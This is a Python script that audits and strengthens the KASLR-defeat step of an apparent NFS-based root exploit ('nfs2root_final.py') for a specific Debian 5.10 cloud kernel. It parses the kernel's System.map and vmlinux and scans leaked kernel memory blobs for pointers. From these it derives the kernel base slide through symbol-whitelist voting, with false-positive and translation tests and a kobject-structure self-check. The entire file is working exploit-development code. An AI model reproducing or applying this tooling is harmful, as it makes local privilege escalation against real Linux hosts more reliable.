#!/usr/bin/env python3
"""slide_audit.py -- offline audit of vote_slide() (nfs2root_final.py:230).

No VM, no network, no /proc/kcore: everything here is derived from
  * the shipped System.map of 5.10.0-46-cloud-amd64 (symbol offsets), and
  * the vmlinux image itself (section bytes, for the rodata-string check), and
  * the leaked blobs we already have (/tmp/*.bin, experiments/*.bin).

It answers three questions:

  1. what does the *current* 18-anchor vote say on every blob we own?
     (baseline: 1 candidate on one blob, count 1 -> < 2 votes -> None)
  2. how well does a *whitelist* vote behave -- every symbol start of the
     image is a legal pointer target, and the candidate slide is the 2 MiB
     page that maximises the number of *distinct* leaked values landing on a
     legal target?  (a superset of the four/six anchors, so it cannot be
     worse, and it is measurable)
  3. what is the false-positive floor?  Monte-Carlo random kernel-shaped
     qwords, plus a translation test (shift a real leak by one 2 MiB page:
     the vote must follow the shift, which proves the peak is not an
     artefact of the symbol set).

usage:
  python3 slide_audit.py [--sysmap F] [--vmlinux F] [blob ...]
"""
import argparse
import bisect
import collections
import glob
import os
import random
import struct
import sys

KTEXT = 0xffffffff81000000
KSTEP = 0x200000
KBASE_RANGE = 0x40000000
# the 18 anchors of nfs2root_final.py:26-33 (and free_chain.py:172)
ANCHORS = (0x1262c0, 0x17d0e40, 0x17d8cc0, 0x1802b20,
           0x350c0, 0x35180, 0x39740, 0xe3a000, 0xe445c0, 0xe44ee0,
           0xe45700, 0xe457c0, 0xe458e0, 0xe46580, 0xe46fc0, 0xe48fa0,
           0x16521e0, 0x16526e8)
KLO, KHI = 0xffffffff80000000, 0xffffffffc0000000   # kernel-image shaped
CANON = 0xffff000000000000

DEFAULT_SYSMAP = "/tmp/dbg/usr/lib/debug/boot/System.map-5.10.0-46-cloud-amd64"
DEFAULT_VMLINUX = "/tmp/dbg/usr/lib/debug/boot/vmlinux-5.10.0-46-cloud-amd64"


# ---------------------------------------------------------------- ELF (no deps)
def elf_sections(path):
    """return [(name, addr, data)] for SHF_ALLOC PROGBITS sections"""
    f = open(path, "rb")
    hdr = f.read(64)
    e_shoff = struct.unpack_from("<Q", hdr, 0x28)[0]
    e_shentsize = struct.unpack_from("<H", hdr, 0x3a)[0]
    e_shnum = struct.unpack_from("<H", hdr, 0x3c)[0]
    e_shstrndx = struct.unpack_from("<H", hdr, 0x3e)[0]
    shs = []
    for i in range(e_shnum):
        f.seek(e_shoff + i * e_shentsize)
        sh = f.read(e_shentsize)
        shs.append(dict(name=struct.unpack_from("<I", sh, 0)[0],
                        type=struct.unpack_from("<I", sh, 4)[0],
                        flags=struct.unpack_from("<Q", sh, 8)[0],
                        addr=struct.unpack_from("<Q", sh, 0x10)[0],
                        off=struct.unpack_from("<Q", sh, 0x18)[0],
                        size=struct.unpack_from("<Q", sh, 0x20)[0]))
    strtab_off = shs[e_shstrndx]["off"]
    out = []
    for sh in shs:
        f.seek(strtab_off + sh["name"])
        nm = b""
        while True:
            c = f.read(1)
            if c in (b"\x00", b""):
                break
            nm += c
        sh["sname"] = nm.decode()
        if not (sh["flags"] & 2) or sh["type"] != 1:      # ALLOC + PROGBITS
            continue
        f.seek(sh["off"])
        out.append((sh["sname"], sh["addr"], f.read(sh["size"])))
    f.close()
    return out


class Image:
    def __init__(self, sysmap, vmlinux):
        self.syms = []
        for line in open(sysmap):
            p = line.split()
            if len(p) == 3:
                self.syms.append((int(p[0], 16), p[1], p[2]))
        self.syms.sort()
        self.starts = set(s[0] for s in self.syms)
        self.addrs = [s[0] for s in self.syms]
        self.secs = elf_sections(vmlinux)
        self.rodata = [(a, d) for n, a, d in self.secs if ".rodata" in n]

    def sym(self, a):
        i = bisect.bisect_right(self.addrs, a) - 1
        if i < 0:
            return "?"
        return "%s+0x%x" % (self.syms[i][2], a - self.syms[i][0])

    def section(self, a):
        for n, base, d in self.secs:
            if base <= a < base + len(d):
                return n
        return None

    def string_at(self, a, maxlen=64):
        """return the C string at a if a is its first byte, else None"""
        for base, d in self.rodata:
            if base <= a < base + len(d):
                o = a - base
                if o and d[o - 1:o] != b"\x00":
                    return None                    # not a string start
                s = d[o:o + maxlen].split(b"\x00")[0]
                if not (2 <= len(s) < maxlen):
                    return None
                if all(32 <= c < 127 for c in s):
                    return s.decode()
                return None
        return None


# ------------------------------------------------------------- leak primitives
def align_residue(blob):
    """the blob starts at slot->sl_data = slot+0x47, so 8-byte aligned words
    sit at a single residue class; find it from canonical pointers."""
    c = collections.Counter()
    for o in range(0, len(blob) - 8):
        q = struct.unpack_from("<Q", blob, o)[0]
        if CANON <= q < 0xffffffffffffffff:
            c[o % 8] += 1
    return c.most_common(1)[0][0] if c else 0


def kernel_qwords(blob, residue):
    out = []
    for o in range(residue, len(blob) - 8, 8):
        q = struct.unpack_from("<Q", blob, o)[0]
        if KLO <= q < KHI:
            out.append((o, q))
    return out


def legacy_vote(blob):
    """byte-for-byte copy of nfs2root_final.py:230-242"""
    v = collections.Counter()
    for o in range(0, len(blob) - 8):
        q = struct.unpack_from("<Q", blob, o)[0]
        if not (KTEXT <= q < KTEXT + KBASE_RANGE):
            continue
        for a in ANCHORS:
            s = q - KTEXT - a
            if 0 <= s < KBASE_RANGE and s % KSTEP == 0:
                v[s] += 1
    if not v:
        return None, v
    s, n = v.most_common(1)[0]
    return (s if n >= 2 else None), v


def whitelist_profile(img, qs, step=KSTEP):
    """for every candidate slide: (n_matches, n_distinct_targets)"""
    prof = {}
    for s in range(0, KBASE_RANGE, step):
        hits = [(o, q) for o, q in qs if (q - s) in img.starts]
        prof[s] = (len(hits), len(set(q for _, q in hits)), hits)
    return prof


def string_score(img, qs, s):
    got = []
    for o, q in qs:
        t = img.string_at(q - s)
        if t:
            got.append((o, t))
    return got


def decide(prof, min_hits=4, ratio=4.0):
    """A slide is accepted iff the best 2 MiB page explains at least
    `min_hits` leaked words *and* at least `ratio` times more words than the
    runner-up.  The ratio test is what makes this scale-free: with a 1 MiB
    window (2000 kernel-shaped words) the noise mean per candidate page grows
    to ~40, but the true page converts ~half of the words and the runner-up
    stays at the noise level."""
    order = sorted(prof.items(), key=lambda kv: (kv[1][0], kv[1][1]), reverse=True)
    if not order:
        return None, order
    best_s, (nm, nd, _) = order[0]
    second = order[1][1][0] if len(order) > 1 else 0
    ok = nm >= min_hits and nm >= ratio * max(second, 1)
    return (best_s if ok else None), order


def kobject_shape(img, blob, slide, residue):
    """Independent, slide-consuming self-check, used when the leaked page is a
    kmalloc-64 `struct kobject` slab (which is what the one good leak is):
      kobject = 64 bytes, ktype at +0x28, name at +0x00, kref at +0x38.
    count chunks whose ktype is an exact *data* symbol and whose name points at
    a printable C string of the image.
    Returns [(blob_off, ktype_sym, name_str)].
    """
    best = []
    for k in range(8):                                # chunk base mod 64 unknown
        ok = []
        for base in range(residue + 8 * k, len(blob) - 0x40, 0x40):
            ktype = struct.unpack_from("<Q", blob, base + 0x28)[0]
            if (ktype - slide) not in img.starts:
                continue
            name = struct.unpack_from("<Q", blob, base)[0]
            if not (KTEXT <= name < 0xffffffffc0000000):
                continue
            st = img.string_at(name - slide)
            if not st:
                continue
            ok.append((base, img.sym(ktype - slide), st))
        if len(ok) > len(best):
            best = ok
    return best


def signal_plus_noise(img, path, extra=100, seed=7):
    """real leak + `extra` random kernel-shaped words in the same page."""
    random.seed(seed)
    blob = bytearray(open(path, "rb").read())
    for _ in range(extra):
        o = random.randrange(0, len(blob) - 8) // 8 * 8
        struct.pack_into("<Q", blob, o,
                         KTEXT + KSTEP * random.randrange(0, 256)
                         + random.randrange(0, 0x200000) // 8 * 8)
    res = align_residue(bytes(blob))
    qs = kernel_qwords(bytes(blob), res)
    s, order = decide(whitelist_profile(img, qs))
    return s, (order[0][1][0], order[1][1][0] if len(order) > 1 else 0)


# ------------------------------------------------------------------- reporting
def audit(img, path):
    blob = open(path, "rb").read()
    res = align_residue(blob)
    qs = kernel_qwords(blob, res)
    lv, lprof = legacy_vote(blob)
    prof = whitelist_profile(img, qs)
    s, order = decide(prof)
    print("%-26s %5dB  residue=%d  kernel-range qwords=%2d" %
          (os.path.basename(path), len(blob), res, len(qs)))
    print("    legacy 18-anchor vote : %s  (best=%s n=%d, threshold 2)" % (
        "None" if lv is None else hex(lv),
        hex(lprof.most_common(1)[0][0]) if lprof else "-",
        lprof.most_common(1)[0][1] if lprof else 0))
    if order:
        for k, (nm, nd, hits) in order[:3]:
            if nm == 0:
                break
            strs = string_score(img, qs, k)
            print("    whitelist S=%#010x  matches=%2d distinct=%2d  strings=%s" % (
                k, nm, nd, [t for _, t in strs][:6]))
            if k == (s if s is not None else k):
                for o, q in hits[:8]:
                    print("        blob+%04x %016x -> %s" % (o, q, img.sym(q - k)))
    print("    => accepted slide: %s" % (hex(s) if s is not None else "None"))
    if s is not None:
        shape = kobject_shape(img, blob, s, res)
        print("    kobject-shape self-check: %d well-formed chunks %s" % (
            len(shape), ["%s=%r" % (k, n) for _, k, n in shape[:6]]))
    if order:
        print("    ratio best/second = %d/%d" % (order[0][1][0],
              order[1][1][0] if len(order) > 1 else 0))
    return dict(path=path, residue=res, nq=len(qs), legacy=lv,
                slide=s, best=order[0][0] if order else None,
                best_nd=order[0][1][1] if order else 0)


def noise_floor(img, trials=200, nptr=40, seed=1):
    random.seed(seed)
    dist = []
    for _ in range(trials):
        blob = bytearray(3840)
        for _ in range(nptr):
            o = random.randrange(0, 3832) // 8 * 8
            q = (KTEXT + KSTEP * random.randrange(0, 256)
                 + random.randrange(0, 0x200000) // 8 * 8)
            struct.pack_into("<Q", blob, o, q)
        prof = whitelist_profile(img, kernel_qwords(bytes(blob), 0))
        s, order = decide(prof)
        dist.append((order[0][1][0] if order else 0,
                     order[1][1][0] if len(order) > 1 else 0,
                     1 if s is not None else 0))
    hist = collections.Counter((b, r) for b, r, _ in dist)
    fa = sum(x for _, _, x in dist) / len(dist)
    return hist, fa


def translation_test(img, path, shift=KSTEP):
    """shift every kernel-shaped qword by `shift`: the accepted slide must
    move by exactly the same amount (the peak is not an artefact of the
    symbol set)."""
    blob = open(path, "rb").read()
    qs = kernel_qwords(blob, align_residue(blob))
    qs2 = [(o, q + shift) for o, q in qs]
    s2, order = decide(whitelist_profile(img, qs2))
    return s2, (order[0][1][0] if order else 0)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--sysmap", default=DEFAULT_SYSMAP)
    ap.add_argument("--vmlinux", default=DEFAULT_VMLINUX)
    ap.add_argument("blobs", nargs="*")
    a = ap.parse_args()
    img = Image(a.sysmap, a.vmlinux)
    print("[*] %d symbols, %d image sections" % (len(img.syms), len(img.secs)))
    blobs = a.blobs or (sorted(glob.glob("/tmp/*.bin"))
                        + sorted(glob.glob(os.path.join(
                            os.path.dirname(os.path.abspath(__file__)), "*.bin"))))
    rows = []
    for p in blobs:
        rows.append(audit(img, p))
    print("\n[*] summary")
    print("    blobs=%d  legacy-vote non-None=%d  whitelist accepted=%d" % (
        len(rows), sum(1 for r in rows if r["legacy"] is not None),
        sum(1 for r in rows if r["slide"] is not None)))
    print("\n[*] false-positive floor of the (min_hits=4, ratio=4) rule")
    for nptr in (10, 40, 400):
        hist, fa = noise_floor(img, nptr=nptr, trials=60 if nptr > 100 else 200)
        print("    %3d random kernel-shaped ptrs -> accepted=%.3f  max(best/2nd)=%s" % (
            nptr, fa, max(hist)))
    print("\n[*] signal + noise (real leak + 100 random kernel-shaped words)")
    for p in blobs:
        r = [x for x in rows if x["path"] == p][0]
        if r["nq"]:
            s2, (b2, sec2) = signal_plus_noise(img, p)
            print("    %-26s -> %s (best/2nd=%d/%d, truth=%s)" % (
                os.path.basename(p), hex(s2) if s2 is not None else None,
                b2, sec2, hex(r["best"])))
    print("\n[*] translation test (+%#x on every kernel-shaped word)" % KSTEP)
    for p in blobs:
        r = [x for x in rows if x["path"] == p][0]
        if r["nq"]:
            s2, n2 = translation_test(img, p)
            print("    %-26s best=%s (n=%d)  shifted best=%s (n=%d)  expected %s" % (
                os.path.basename(p), hex(r["best"]) if r["best"] else None,
                r["best_nd"], hex(s2) if s2 is not None else None, n2,
                hex(r["best"] + KSTEP) if r["best"] is not None else "-"))
    return 0


if __name__ == "__main__":
    sys.exit(main())
